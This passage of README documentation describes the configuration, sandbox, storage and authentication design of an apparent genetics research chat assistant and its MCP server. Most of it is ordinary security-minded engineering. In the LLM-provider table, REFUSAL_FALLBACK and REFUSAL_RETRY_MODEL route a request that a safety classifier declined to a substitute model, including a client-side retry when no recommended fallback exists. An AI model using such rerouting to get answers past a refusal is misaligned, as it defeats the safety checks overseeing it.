**System prompt orchestration guidance**: The default system prompt (`config/defaults.py`) includes a "Subagent Orchestration" section — emitted **only when `launch_subagents` is in the resolved tool list**, so with `ENABLE_SUBAGENTS=false` the model is neither given the tool nor told about it — that tells the LLM:
- When to use subagents vs direct tool calls (parallel independent tasks vs simple lookups)
- Available skills and their best use cases
- How to structure subagent tasks (self-contained questions, pass context explicitly, split by skill not entity)

**Skill instructions**: Each skill has a markdown instruction file in `skills/instructions/` that serves as the subagent's system prompt. Instructions include:
- Guidelines for structured output format (exact numbers, systematic organization)
- Error handling rules (report missing data explicitly, handle tool failures gracefully)
- Data source mapping guidance (use `list_datasets` to discover datasets, case-sensitive data types)
- Scope constraints (e.g., data extraction skills should not interpret, just organize)

**Execution flow**:
1. Main agent calls `launch_subagents` with a list of skill+query tasks
2. `SubagentService` validates skills and launches subagents in parallel via `asyncio.gather()`
3. Each subagent runs its own agentic loop (non-streaming) with Claude API
4. Progress callbacks stream status to the user via `asyncio.Queue`
5. Results (including per-subagent token counts) are collected and returned to the main agent
6. Main agent synthesizes subagent outputs into its response

**Security**:
- Each skill names the tools it gets (`skills/definitions.py`), so retuning a tool profile for
  the main agent cannot widen a subagent's surface
- File access is read-only and restricted to `SUBAGENT_ALLOWED_PATHS`
- Only the `data_analysis` skill can execute code: it is the one skill that names
  `run_analysis`, and the execution is minted against the caller's authenticated identity
  threaded into `run_subagents` (see **Identity** above); a caller that threads none gets
  `run_analysis`'s own refusal
- Per-subagent timeout

## Configuration

All configuration is via environment variables (`.env` file supported):

### Required

| Variable | Description |
|----------|-------------|
| `GENETICS_API_URL` | Base URL of the genetics REST API |
| `BIGQUERY_API_URL` | Base URL of the BigQuery proxy API |

### Upstream service access (optional)

| Variable | Description | Default |
|----------|-------------|---------|
| `GENETICS_PUBLIC_API_URL` | Externally reachable base URL used when building download links shown to users; falls back to `GENETICS_API_URL`, which in a cluster is an internal address | `GENETICS_API_URL` |
| `INTERNAL_API_SECRET` | Shared secret sent as `Authorization: Bearer` on every call to results-api and the BigQuery proxy. Optional only for a local run against services that require no internal auth: since `genetics-results-suite-618` the **deployed** entrypoints refuse to start without it (`config.settings.require_internal_api_secret()`, called from `mcp_server.main()` on the remote transports and from `chat_api`'s lifespan when `REQUIRE_AUTH` is true), because the alternative was sending every call **anonymously** with no local signal and nothing in the far end's log to tell it apart from an authenticated one. Only attached to `ToolExecutor.client` — the separate `external_client` carries no default auth, so the secret can never leak to a third-party API such as MouseMine or myvariant.info. The pruned sandbox install holds none by design and uses `SANDBOX_TOKEN_FILE` instead; since `genetics-results-suite-4h6.44` it is no longer exempt from needing *a* credential — a pruned install with neither raises `SandboxCredentialError` at client construction | - |
| `SANDBOX_TOKEN_FILE` | Path (never the tokens) to the per-execution token file the sandbox supervisor writes before it forks — a JSON object keyed by audience, `{"db-api": ..., "results-api": ...}`. Read **once** and unlinked on the first client build (`tools/executor.py`), then attached per request bound to the destination's audience; mutually exclusive with `INTERNAL_API_SECRET`, and a file that does not yield a usable pair raises rather than degrading to no credential. Set only by the supervisor in the sandbox image; unset everywhere else. Read-once-and-unlink is **not** an exposure bound — see `genetics-results-suite-4h6.55` | - |
| `CHAT_BACKEND_URL` | Base URL of the chat backend, used by the MCP server to validate per-user API tokens via `POST /v1/tokens/validate` when the two services do not share a filesystem, and to consult runtime access grants via `GET /v1/access-grants/check` (`access_check.py`). Authenticated with `INTERNAL_API_SECRET` | - |
| `CONFIG_PROFILE` | The deployment's data profile (genetics-results-suite `configs/datasets.yaml`), the same variable `schema_docs` gates views on. Tools whose data only some profiles serve are withdrawn by `Settings.disabled_tools` everywhere else, failing closed when it is unset | unset |
| `SANDBOX_ENABLED` | Whether a sandbox supervisor is actually serving `SANDBOX_URL`. False withholds `run_analysis` from every resolved tool list — and, since the prompt is built from that list, its guidance too. A deployment fact, flipped by the deploy that creates the sandbox | `false` |
| `CELL_TYPE_EXPRESSION_ENABLED` | Whether this deployment's results-api has a cell-type expression release pointer. False (or a `CONFIG_PROFILE` outside `CELL_TYPE_EXPRESSION_PROFILES`) withholds `get_cell_type_expression`. The SDK's `genetics.cell_type_expression` is gated on the profile half alone (`sdk/__init__.py`'s `_PROFILE_GATED`, read from `CONFIG_PROFILE` at import, failing closed): unbound and unlisted off those profiles, bound on them and failing with `not_available` while the flag is false. Same truthy parsing as `SANDBOX_ENABLED` | `false` |
| `PROTEIN_STRUCTURE_ENABLED` | Whether this deployment's results-api has a protein structure release pointer. False (or a `CONFIG_PROFILE` outside `PROTEIN_STRUCTURE_PROFILES`) withholds the tools in `PROTEIN_STRUCTURE_TOOLS`, the `protein` source of `get_variant_annotations` and the code-surface prompt block. The SDK's `genetics.protein_*` functions are gated on the profile half alone (`_PROFILE_GATED`), failing with `not_available` where the route is not registered. Same truthy parsing as `SANDBOX_ENABLED` | `false` |
| `ENCODE_REGULATORY_ENABLED` | Whether this deployment's BigQuery dataset has the ENCODE regulatory hub views loaded (rendered by the suite's deploy from the `encode_regulatory_enabled` tfvar). False (or a `CONFIG_PROFILE` outside `ENCODE_REGULATORY_PROFILES`) withholds the two regulatory-element tools and the hub's prompt blocks. The SDK's `genetics.regulatory_elements_by_*` are gated on the profile half alone | `false` |
| `SANDBOX_URL` | Base URL of the code-execution sandbox supervisor. **One value, deliberately** — it names the in-cluster Service in production and the local Docker container in development, and `sandbox_client.py` branches on nothing else, because the wire contract is identical in both deployments. **No default**: building a `SandboxClient` without it raises `SandboxNotConfigured` before any request is sent (`genetics-results-suite-6um`), because the default it used to carry — `127.0.0.1:8080` — is db-api's port on a dev machine, and a real authenticating service's 404s and auth errors classify as sandbox failures instead of "nothing is configured". Set in the cluster by `k8s/deployments/chat-backend.yaml` (`http://sandbox.genetics.svc.cluster.local:8080`) and locally by `dev-stack.sh` | - |
| `URL_FETCHER_URL` | Base URL of the url-fetcher, the egress-holding pod that fetches an external file on chat-backend's behalf (`url_fetch_client.py`). **No default**, for the same reason `SANDBOX_URL` has none: a guessed address points a `POST /fetch` at whatever occupies a common port on a dev machine, and that service's answers classify as fetcher failures instead of "nothing is configured". Building a `UrlFetchClient` without it raises `UrlFetchNotConfigured` before any request is sent. In the cluster it is `http://url-fetcher.genetics.svc.cluster.local:8090` | - |
| `URL_FETCH_CACHE_TTL_SECONDS` | Lifetime of an entry in the per-user fetch cache. The cache is keyed on `(user, url)` and lives **in memory only** — never the chat PVC, which holds conversations and carries retention obligations remotely fetched bytes have no business inheriting. At or below zero disables caching, which changes nothing but latency | `900` |
| `URL_FETCH_CACHE_MAX_BYTES` | Total decoded bytes the fetch cache holds before evicting in insertion order. A single fetch is capped by the fetcher itself (`url_fetch_client.MAX_FETCH_BYTES`), and the default holds two fetches at that cap. At or below zero disables caching | `33554432` |
| `GATEWAY_IDENTITY_SECRET` | The provenance secret auth-gateway sends as `X-Gateway-Auth` on its two chat locations, after it has verified an oauth2-proxy session. Held by auth-gateway and chat-backend **only** — not mcp-server, not results-api, not the sandbox — which is what makes it a fact those services cannot forge by choosing a header. Sandbox dispatch (`run_analysis`) requires it; nothing else does. Unset or non-ASCII under `REQUIRE_AUTH=true` refuses every dispatch and logs an `ERROR` at startup, never the reverse | - |
| `SANDBOX_TOKEN_SIGNING_KEY` | HS256 key for the per-execution sandbox tokens, held only by chat-backend (mint) and db-api/results-api (verify). Separate from `INTERNAL_API_SECRET` on purpose: separate blast radius, independent rotation, and the sandbox holds neither. Unset means **no execution runs** — `mint_execution_tokens` raises `SandboxTokenUnavailable` rather than returning `None`, since every fallback is either "send no credential" or "send the shared secret" | - |

### LLM providers (for chat API)

| Variable | Description | Default |
|----------|-------------|---------|
| `ANTHROPIC_API_KEY` | Anthropic API key for Claude | - |
| `OPENAI_API_KEY` | OpenAI API key. Still read and still plumbed through, but unreachable: `stream_chat` refuses `provider="openai"` with a 400 since `genetics-results-suite-c4s` | - |
| `DEFAULT_MODEL` | Default chat model. The nightly analysis job does not read it: `ANALYZE_TOPIC_MODEL` / `ANALYZE_QUALITY_MODEL` have their own defaults | `claude-fable-5-2` |
| `TEMPERATURE` | Sampling temperature. Unset by default: `model_rejects_temperature()` (in `settings.py`) knows that Fable and Opus 4.7+ reject the parameter outright, so it is opt-in for the models that still accept it | unset |
| `MAX_TOKENS` | Output token ceiling per model call. Caps thinking and visible text together; only generated tokens are billed, so headroom is cheap, but one turn must still finish inside the 5-minute per-iteration timeout | `16384` |
| `MAX_CONTINUATIONS` | How many times a turn stopped by `stop_reason: max_tokens` is resumed before the truncation is reported to the user | `3` |
| `MAX_TURN_COST_USD` | What one user turn may spend before it is told to finish. Checked after each model call's cost is booked and before its tools are dispatched; the tools the crossing call asked for still run, and the next call carries their results with `tool_choice: none` and `FINISH_TURN_PROMPT`, so the answer is written from what was gathered. The user sees a "reached its cost budget" notice after that answer. A call that crossed the line while ending the turn reports nothing, since nothing was cut. `0` disables it | `20.0` |
| `MAX_TURN_COST_HARD_USD` | The unconditional stop above that: the loop ends at the first model call that crosses it with the turn still open, and the user gets a "reached its cost limit" notice. Every other bound here limits a failure shape known in advance; this one limits the bill for shapes that are not. Checked before the finish budget, so a value at or below it makes the stop the only guard. `0` disables it | `50.0` |
| `REFUSAL_FALLBACK` | Who answers when a safety classifier declines a request: `default` lets Anthropic pick by refusal category, a model id pins the substitute, empty shows the refusal to the user. Sent only to models that run the classifiers (Fable, Mythos, Opus 5+) | `default` |
| `REFUSAL_RETRY_MODEL` | Who answers, client side, when a refusal stands after the server-side fallback — a category with no recommended fallback, or a streaming decline inside an open tool-use block. The refusal's fallback-credit token is redeemed on the retry so the new model's cache write is priced as a read. Must be one of the refused model's permitted credit targets (Opus 4.8 or Opus 5 for Fable); empty shows the refusal to the user | `claude-opus-5` |
| `ANTHROPIC_MAX_RETRIES` | Attempts the streaming call makes over connection errors, 5xx and `overloaded_error`, with exponential backoff | `3` |
| `ANTHROPIC_RETRY_RATE_LIMIT` | Whether an Anthropic **429** is also retried. Off by default and deliberately so: a 429 means the account's capacity is spent, so retrying in front of a waiting user buys a longer spinner and takes capacity from the next request. A benchmark has no waiting user and turns it on | `false` |
| `ANTHROPIC_RETRY_AFTER_MAX_S` | Ceiling on a honoured `retry-after`. Above it the wait is refused and the error propagates rather than being silently clamped — returning before the server said to is what the header asks us not to do | `60` |
| `APP_NAME` | Product/brand name substituted into the assistant persona system prompt | `FinnGenie` |
| `PROMPT_VARIANT` | Which registered system-prompt variant this deployment serves (see "Prompt variants"). Empty, or a name this build does not define, serves `DEFAULT_PROMPT_VARIANT` and logs a warning | `condensed` |

### myvariant.info (optional, chat-backend only)

| Variable | Description | Default |
|----------|-------------|---------|
| `MYVARIANT_API_URL` | myvariant.info API base URL | `https://myvariant.info/v1` |

### UniProt (optional, chat-backend only)

| Variable | Description | Default |
|----------|-------------|---------|
| `UNIPROT_API_URL` | UniProt REST API base URL (entries, search, sequences) | `https://rest.uniprot.org` |
| `EBI_PROTEINS_API_URL` | EBI Proteins API base URL (protein↔genome coordinate mapping) | `https://www.ebi.ac.uk/proteins/api` |
| `UNIPROT_CACHE_TTL` | TTL in seconds for cached UniProt responses; `0` disables caching | `86400` (24 h) |

### ChEMBL (optional, chat-backend only)

| Variable | Description | Default |
|----------|-------------|---------|
| `CHEMBL_API_URL` | ChEMBL REST API base URL (targets, mechanisms, molecules, indications, activities) | `https://www.ebi.ac.uk/chembl/api/data` |
| `CHEMBL_CACHE_TTL` | TTL in seconds for cached ChEMBL responses; `0` disables caching | `86400` (24 h) |

### AlphaGenome (optional, chat-backend only)

| Variable | Description | Default |
|----------|-------------|---------|
| `ALPHAGENOME_ENABLED` | Whether this deployment offers AlphaGenome at all — the deployment's intent, independent of whether a key happens to be configured. Same truthy parsing as `SANDBOX_ENABLED` | `false` |
| `ALPHAGENOME_API_KEY` | AlphaGenome Atlas API key. Either this unset or `ALPHAGENOME_ENABLED` false is a supported deployment: `Settings.disabled_tools` then withdraws `get_alphagenome_variant_predictions` and `compare_alphagenome_with_measured`, so neither tool is advertised and their shared opt-in prompt block is never assembled | _(unset)_ |
| `ALPHAGENOME_CACHE_TTL` | TTL in seconds for the in-process prediction cache; `0` disables caching. Nothing is written to disk | `3600` (1 h) |

### Search tools (optional)

| Variable | Description |
|----------|-------------|
| `TAVILY_API_KEY` | Tavily API key for web search |
| `PERPLEXITY_API_KEY` | Perplexity API key for literature search |
| `LITERATURE_SEARCH_BACKEND` | Backend when the chat request carries no `literature_backend`: `perplexity` (default) or `europepmc`. The model cannot select a backend |

### Database and storage

Defaults are read from `config/settings.py` by `scripts/gen-doc-blocks.py`; the descriptions
are kept in that script.

<!-- BEGIN GENERATED: database-env -->

| Variable | Description | Default |
|----------|-------------|---------|
| `LLM_CONFIG_DB` | Path to LLM config SQLite DB | `/mnt/disks/data/llm_config.db` |
| `CHAT_HISTORY_DB` | Path to chat history SQLite DB | `/mnt/disks/data/chat_history.db` |
| `TURN_DRAIN_TIMEOUT_S` | How long shutdown waits for chat turns whose clients are gone before cancelling them; keep it inside the pod's termination grace period together with uvicorn's own drain | `270` |
| `ATTACHMENT_STORAGE_PATH` | Path for file attachment storage | `/mnt/disks/data/attachments` |
| `MAX_ATTACHMENT_SIZE` | Max attachment size in bytes; data files are further capped at `sandbox_client.MAX_INPUT_BYTES` (not configurable) | `52428800` (50 MiB) |
| `MAX_MESSAGE_CHARS` | Max typed-text characters in a single user message (excludes attachments) | `50000` |
| `MAX_REQUEST_CHARS` | Cap on total text across **all** messages in one chat request, images excluded. Deliberately generous — replayed tool results are legitimately far larger than a typed message — so it bounds the payload rather than policing use | `2000000` |
| `HISTORY_PRUNE_TRIGGER_CHARS` | Serialised size of the replayed history past which the oldest tool results are cleared from the model's view (see "Replayed tool results are cleared past a budget"). About 300K tokens of JSON. `0` disables the pass | `900000` |
| `HISTORY_PRUNE_TARGET_CHARS` | What a clearing pass brings the history under. The gap below the trigger is how much growth each prompt-cache rewrite buys | `600000` |
| `HISTORY_PRUNE_KEEP_TURNS` | The newest assistant turns whose tool results are never cleared, since the model is answering a follow-up to them | `2` |
| `MAX_MESSAGES_PER_REQUEST` | Cap on the number of messages in one chat request | `500` |
| `MAX_ATTACHMENTS_PER_MESSAGE` | Max attachment blocks (image/document/data-file reference) per message | `10` |
| `MAX_FILE_BLOCK_BYTES` | Cap in UTF-8 bytes on one `[File: ...]` reference block, in any turn; mirrored by the browser | `8192` |
| `DOWNLOAD_STORAGE_PATH` | Path for tool result download files | `/mnt/disks/data/downloads` |
| `DOWNLOAD_TTL_SECONDS` | TTL for download files in seconds | `2592000` (30 days) |

<!-- END GENERATED: database-env -->

**Both SQLite databases run in WAL mode**, set by `ThreadLocalDB._create_connection` in
`db/singleton.py`, the base both database classes share. Under the default rollback journal a reader is refused while a write is
being applied (commit takes an EXCLUSIVE lock), and a writer's commit is refused while any
reader still holds a read transaction; WAL removes both directions. For `llm_config.db` the
mixed read+write hot path is API-token validation: `validate_api_token` runs a SELECT plus a
bookkeeping UPDATE and COMMIT on every MCP request (`mcp_server.py:_validate_user_token`, and
`routers/api_tokens.py` for the cross-pod HTTP fallback). The per-request settings,
tool-description and instruction-set reads and writes in `routers/llm_config.py` hit the same file
from the same process, as does the instruction-set lookup on every chat turn that names one. Journal mode is a property of the file, not of the connection: the pragma converts an
existing database once (preserving its contents) and is a no-op on every connection after that,
so no migration step is involved and an image without the pragma still reads the converted file.
That one-time conversion, unlike the no-op, does need the write lock and raises
`database is locked` if another connection is mid-transaction — but it runs inside
`LLMConfigDB.__init__`, before the `Singleton` metaclass publishes the instance or
`get_llm_config_db` assigns it, and a failure there is self-healing: `_llm_config_db` is left
`None`, so the next request constructs it again.
WAL leaves `-wal` and `-shm` files beside the database on the `chat-data` PVC; the backup is a
block-level GCE disk snapshot of that PVC, so they are captured with it and recovered on next
open. `synchronous` and `busy_timeout` are left at their defaults (`FULL`, 5s) in both, so
durability is unchanged — but availability on a read-only or full volume is not. The pragma is
unconditional and `_create_connection` is the connection-cache factory, so if it raises, no
connection exists at all and reads fail with it: a read-only database file or directory now
fails at `attempt to write a readonly database` during construction instead of degrading to
working reads, and a WAL database cannot be opened on a full filesystem because opening one
creates a 32 KB `-shm`. Nothing is lost — everything reads again once the volume is writable —
and that read-only condition has occurred on this PVC before (see the `CAP_DAC_OVERRIDE` note
in `genetics-results-suite/k8s/deployments/chat-backend.yaml`), but `chat_history_db.py` has
had the same property on the same PVC all along, so the service is already broken in those
scenarios. The pod itself stays `Running` and `Ready` throughout — both probes hit `/healthz`
(`chat_api.py`), which returns `{"status": "ok"}` without touching a database — so what fails is
every request that reaches SQLite, not the pod.

Reverting is a code change, not a data migration: drop the pragma and run
`PRAGMA journal_mode = DELETE` once, which checkpoints the WAL back into the database and
removes the sidecars. It needs *nothing* holding the file open, which a rolling restart does not
give you — `get_llm_config_db`/`get_chat_history_db` open the file on the first request that
touches it and cache the connection for the process lifetime, so any chat-backend pod that has
served traffic still holds it, and against a running pod the pragma raises `database is locked`
and leaves the sidecars in place. `replicas: 1` with a `Recreate` strategy only guarantees that
no two pods hold the file at once. Scale the deployment down first:

```bash
kubectl -n genetics scale deploy/chat-backend --replicas=0
# then run the pragma against /data/llm_config.db from a one-shot Job or debug pod
# that mounts the chat-data PVC, and scale back up:
kubectl -n genetics scale deploy/chat-backend --replicas=1
```

For `llm_config.db` a scaled-down chat-backend is the only holder. `chat_history.db` has a
second one: the `analyze-conversations` CronJob
(`genetics-results-suite/k8s/deployments/analyze-conversations-cronjob.yaml`) mounts the same
PVC read-write and opens that database nightly at 02:30, so suspend it as well before reverting
that file. A collision only makes the pragma fail loudly; it does not corrupt anything.

**Which version of a config row is "current", and how its timestamp is read.** The
tool-description and user-setting tables in `llm_config.db` are append-only histories, and
`changed_at` is `CURRENT_TIMESTAMP` with one-second resolution, so two saves to the same key
inside one second tie on it. The winner is the `(changed_at, id)` maximum in every accessor —
`id` is an AUTOINCREMENT sequence, so it orders tied rows by the order they were written — which
is why the singular reads order by `changed_at DESC, id DESC` and the plural ones take `MAX(id)`
within the `MAX(changed_at)` group. No timestamp column in the file carries `NOT NULL` or a
format check, so a row written by a migration or a manual fix can hold a NULL or an unparseable
string. Such a stamp degrades to the epoch (`_as_utc_or_epoch`) rather than raising: these are
admin and config reads behind `routers/llm_config.py`, and one unusable row must not 500 a whole
listing. (A chat turn does not reach them — it takes its verbosity off the request body.) The
plural queries join on `IS` rather than `=`, so a key whose rows are *all* unstamped still
resolves to its `MAX(id)` row — the row the singular accessor returns for it — instead of
dropping out of the listing. Only the equality is relaxed: an unstamped row never outranks a
stamped one for the same key, since `MAX` ignores NULLs. `IS` and not a `COALESCE` on both sides:
coalescing is null-safe too, but it collapses the NULL rows onto whichever row holds the sentinel,
and the cost splits by sentinel. Coalescing to `''` or `0` cannot cost a key its usable stamp —
a real stamp outranks both in `MAX`, since `''` sorts below every other string and every integer
below every string — but in a key where *no* row is usably stamped the plural read then takes the
group's highest id, unstamped or not, while the singular one keeps returning the sentinel row, so
the two disagree whenever the unstamped row is the newer.
Coalescing to `CURRENT_TIMESTAMP` is the one that costs both: it equals every row written in the
current second, so the NULL rows collapse onto a usably stamped row and `MAX(id)` can hand the key
to an unstamped one. Timestamps come back from these reads as timezone-aware UTC, because SQLite
stores `CURRENT_TIMESTAMP` as naive UTC and the API serializes them with `.isoformat()`; the saves
and `get_tool_description_history` return aware UTC too, so a `PUT` response and the following
`GET` on one key no longer differ by the process's UTC offset (they still differ in precision —
the save reports `now()` to the microsecond, the read the stored second) and the history head
string-matches the description in force. The `user_comments` accessors now follow
(`genetics-results-suite-ni9`): `get_user_comments` and `list_all_user_comments` parse through
`_as_utc_or_epoch` like the config reads, and `add_user_comment` hands back aware UTC instead of
naive *local*, so a `POST` response and the `GET` of the same row no longer differ by the
process's offset. `list_all_user_comments` is the one that had to stop raising — it backs
`GET /chat/v1/admin/feedback`, so one unusable row 500'd the whole feed. Both halves of that feed
moved together: `chat_history_db.list_sessions_with_comments` returns aware UTC as well, and for
the merge that is the point rather than a tidy-up. The merge key is `(created_at, source, id)`
with `created_at` an `.isoformat()` string, so an aware stamp renders 25 characters against a
naive one's 19; had only one side moved, the shorter string would sort below the longer at every
exact tie and settle it by the suffix instead of by the `(source, id)` tiebreak that is there to
decide it. The key stays total either way, but only with both sides aware does it order ties the way
`genetics-results-suite-qdf` set out. `list_sessions_with_comments` also gained the `id` tiebreak
its `ORDER BY` was missing, so each source's own order is decided before the merge sees it.

### CORS

| Variable | Description | Default |
|----------|-------------|---------|
| `CORS_ORIGINS` | Comma-separated origins allowed to call the chat API from a browser | `http://localhost:3000,http://127.0.0.1:3000` |

The frontend calls the chat API with `withCredentials: true`, and browsers reject a wildcard
`Access-Control-Allow-Origin` on credentialed requests, so origins are listed explicitly
(`settings.cors_origins`, applied in `chat_api.py`). This only matters in dev, where the frontend
runs on its own origin; in prod the frontend and chat API share an origin behind the reverse proxy,
so no cross-origin request is made.

### Authentication (optional)

| Variable | Description |
|----------|-------------|
| `REQUIRE_AUTH` | Require `X-Goog-Authenticated-User-Email` header (`true`/`false`) |
| `MCP_API_KEY` | Comma-separated bearer tokens for MCP server SSE/HTTP transport auth. **Required** for those transports: `main()` exits with an error rather than starting an unauthenticated remote server |
| `MCP_ALLOW_QUERY_TOKEN` | Also accept the token in a `?token=XXX` query parameter (`true`/`false`, default `false`) |
| `API_TOKEN_TTL_DAYS` | Days of inactivity after which a per-user API token expires; every use pushes the deadline out again. `0` disables expiry. Does not apply to `MCP_API_KEY` (default `90`) |
| `GOOGLE_TOKEN_AUDIENCE` | Comma-separated OAuth client ids a Google Identity Token's `aud` must be one of. Unset means the audience is not checked at all. The deployed value is the gcloud CLI's *public* client id, so it buys cross-OAuth-client replay protection only — not identity, and not replay by another service documenting the same gcloud flow (see branch 3 below) |
| `ALLOWED_EMAILS` | Comma-separated email allow-list shared by all JWT bearer paths (Google Identity Token and Keycloak) |
| `ALLOWED_EMAIL_DOMAINS` | Comma-separated email-domain allow-list shared by all JWT bearer paths (default: `finngen.fi`). A literal `*` is allow-all on the proxied identity-header path only; the two JWT bearer paths **refuse** it and log a `WARNING` at startup on a remote transport (`genetics-results-suite-g8i`) |
| `OAUTH_ISSUER` | Keycloak realm issuer URL; enables the OAuth resource-server bearer path when set together with `OAUTH_RESOURCE_URL` |
| `OAUTH_RESOURCE_URL` | Expected `aud` claim (this server's canonical URL) for Keycloak access tokens |
| `OAUTH_JWKS_URI` | Override for the JWKS endpoint; defaults to `<OAUTH_ISSUER>/protocol/openid-connect/certs` |

Tokens are supplied as an `Authorization: Bearer XXX` header. A `?token=XXX` query parameter is also accepted, but only when `MCP_ALLOW_QUERY_TOKEN` is set — off by default, because a credential in a URL is captured where request headers are not: the GKE load balancer's request logs (upstream of the auth-gateway's `token=` redaction), browser history, and the `Referer` header of any outbound link. Enable it only for a client that genuinely cannot set the header (e.g. claude.ai). The query parameter is consulted only when no Bearer header is present, so the header always takes precedence, and a request with neither gets 401.

The bearer auth middleware (`_wrap_with_bearer_auth` in `mcp_server.py`) routes each presented token through four branches in order, mirroring the results-api implementation:

1. **`MCP_API_KEY` shared secret** — constant-time compare against each configured value, on the UTF-8 **bytes** of both sides. `hmac.compare_digest` raises `TypeError` when handed a `str` containing non-ASCII, and `api_keys` is non-empty whenever this wrapper is installed, so every non-ASCII bearer reached at least one comparison — and since this is raw ASGI middleware with no exception handler above it, that surfaced as a **500 rather than a 401** (`genetics-results-suite-zyi`; the fourth instance of this bug in the suite, after results-api, chat-backend's `api_tokens.py` and db-api — `auth/core.py` here was converted to bytes by `genetics-results-suite-th2` but this call site was missed). The raw `authorization` header bytes are also decoded inside a `try`: an `Authorization` value that is not valid UTF-8 raised `UnicodeDecodeError` on the same path, and is now treated as an absent credential, i.e. a 401. The `?token=` fallback below carried the same defect a third time — `scope["query_string"].decode()`, unguarded, a `UnicodeDecodeError` straight out of raw ASGI — and is now caught the same way, an undecodable query string finding no token and falling through to the 401 (`genetics-results-suite-tzi`). All three are pinned in `tests/test_mcp_server.py`, which builds the ASGI scope with raw bytes because httpx refuses to encode a non-ASCII header value or query string and would otherwise fail in the client rather than the server. This gate keeps **UTF-8 on both sides** deliberately, unlike `auth/core.py` below, and no starlette is involved: it decodes the raw ASGI header bytes itself, with UTF-8, so re-encoding with UTF-8 reproduces the wire bytes exactly and anything undecodable is already a 401 before the comparison. Note what switching it would and would not do — switching only the encode would raise `UnicodeEncodeError`, i.e. the 500 this whole line exists to prevent, and switching the decode and the encode together would not change *which* tokens are accepted (the expected side is valid UTF-8 by construction), only where an undecodable value is rejected.
2. **Keycloak OAuth access token (JWT)** — only attempted when `OAUTH_ISSUER` and `OAUTH_RESOURCE_URL` are both set (`settings.oauth_enabled`). If the token contains `.` it is verified with PyJWT against Keycloak's JWKS (fetched and cached via a per-URI singleton `jwt.PyJWKClient`): RS256 signature, `iss == OAUTH_ISSUER`, `aud` includes `OAUTH_RESOURCE_URL` (string or list), and `exp` not expired. The email is taken from the `email` claim only — a token without one is refused, since a service account's `preferred_username` is `service-account-<clientId>` with a caller-chosen clientId — and checked against the same `ALLOWED_EMAILS` / `ALLOWED_EMAIL_DOMAINS` allow-list. The check is `auth/core.py:_matches_allow_list(email, settings, allow_wildcard=False)`, which reproduces oauth2-proxy v7.14.3's matching (case-insensitive, exact address, exact domain, and the `.example.com` / `*.example.com` subdomain forms) with exactly one deliberate divergence: a **literal `*` is refused** on both JWT branches. `*` means "any domain the gateway admits", and the ConfigMap below feeds this value from the same terraform `${OAUTH_EMAIL_DOMAIN}` oauth2-proxy reads — but no gateway sits in front of these two paths for that scope to be relative to, so honouring it would admit any Google-verified or realm-issued account (`genetics-results-suite-g8i`). `*.example.com` is a different value and keeps working. The opt-out is spelled out at both call sites; `allow_wildcard` defaults to `True`, so the proxied path is unaffected. Both JWT branches call *that* rather than `auth/core.py:_email_allowed`, deliberately: `_email_allowed` adds the fail-open preamble described below, which is safe only where a trusted-proxy marker has already run. These branches have no marker — the allow-list is their only authorization — so an unconfigured deployment must refuse here rather than admit every Google-verified account (`genetics-results-suite-ol7`). Any failure (wrong iss/aud/signature, expired, or a JWKS network error) is non-fatal and **falls through** to branch 3 rather than 500-ing.
3. **Google Identity Token (JWT)** — if the token contains `.` it is validated via `google.oauth2.id_token.verify_oauth2_token` using a lazily-initialized singleton `google.auth.transport.requests.Request` (for JWKS caching). The payload must have `email_verified == True`; the email must satisfy the same allow-list (otherwise 401/403). Identity is set to the verified email. `verify_oauth2_token` **skips the `aud` claim when no audience is passed**, so `_audience_allowed` additionally requires `aud ∈ GOOGLE_TOKEN_AUDIENCE` — without it a token minted for a different OAuth client would be accepted as long as its email is allow-listed. The check is inert (with a warning logged per token) while `GOOGLE_TOKEN_AUDIENCE` is unset; the deployment sets it to the gcloud CLI's **public** client id, which is what `gcloud auth print-identity-token` issues — for *everyone*, so what the check is worth is **cross-OAuth-client** replay protection and not identity: it rejects a token addressed to a different client id (ADC's `764086051850-…`, a project-owned client), but *not* one the same user handed to another homegrown service that documents this same `gcloud auth print-identity-token` flow, because that token carries the identical `aud`. The email allow-list carries the whole of the authorization. **This branch is deprecated (still supported, and not being switched off without notice): branch 4 is the recommended programmatic credential.** A project-owned audience was considered and rejected — `gcloud auth print-identity-token` on user credentials cannot request a custom audience, so it would 401 every human caller. Full decision record: `genetics-results-suite/docs/project-spec.md`, "Programmatic credentials: why the per-user API key, not the Google id_token".
4. **Per-user API token** — the recommended programmatic credential, and the one users are pointed at. Fall back to validating against the local LLM config DB (SHA-256 hashed) or via the chat-backend `/v1/tokens/validate` endpoint. Users create tokens from the browser's "MCP and API keys" dialog, i.e. the chat API (`POST /chat/v1/tokens`). That endpoint is `Depends(auth_required)`, which needs the internal-secret marker plus an allow-listed oauth2-proxy identity header, so **no bearer token can mint a token** — a headless caller (CI, service account) needs a human to sign in once and create its key, after which the key works headlessly. Unlike a Google id_token this deployment issues it, can revoke it per user, and ages it out on 90-day idleness.

**Token expiry is idle-based, not absolute.** `user_api_tokens.expires_at` is a *rolling* deadline: `validate_api_token` rejects a token once the deadline has passed, and otherwise pushes it forward to `now + API_TOKEN_TTL_DAYS` (default 90; `0` disables expiry) in the same statement that updates `last_used_at`. A token in regular use therefore never expires, while an abandoned or quietly-leaked one stops working on its own. Rows predating the column have `expires_at IS NULL` and are judged on `COALESCE(last_used_at, created_at) + TTL`, so an actively-used legacy token is not killed the first time it is presented. Timestamps are written in SQLite's own `%Y-%m-%d %H:%M:%S` UTC form so the column stays lexicographically sortable alongside `CURRENT_TIMESTAMP` values; `_as_utc` accepts both that and ISO-8601 when reading. Pushing the deadline is bookkeeping, not part of the decision: it is the one write in `LLMConfigDB` whose failure is logged and swallowed rather than raised, so a locked or full database cannot reject a token the SELECT has already accepted. Every other write accessor rolls back and re-raises, and each of them (reads included) discards a transaction found open on the thread's cached connection, so no failure can hold the write lock against the other writers of `llm_config.db`. `chat_history_db.py` now carries the same guard (`genetics-results-suite-4um`): WAL made the trigger rarer there, not impossible, and a failed COMMIT is unaffected by journal mode. The methods that run several DMLs under one commit — `add_message` (message plus the session touch), `fork_session` (the session plus every copied message), `upsert_analysis` (the analysis row plus its issue rows) — put all of their statements inside the one `try`, so a failure partway leaves neither half rather than a session holding a truncated conversation. The discard on entry cannot cost them anything: each runs it once before its own first statement, and no accessor calls another after opening a transaction (`fork_session`'s only nested read runs before its first `INSERT`).

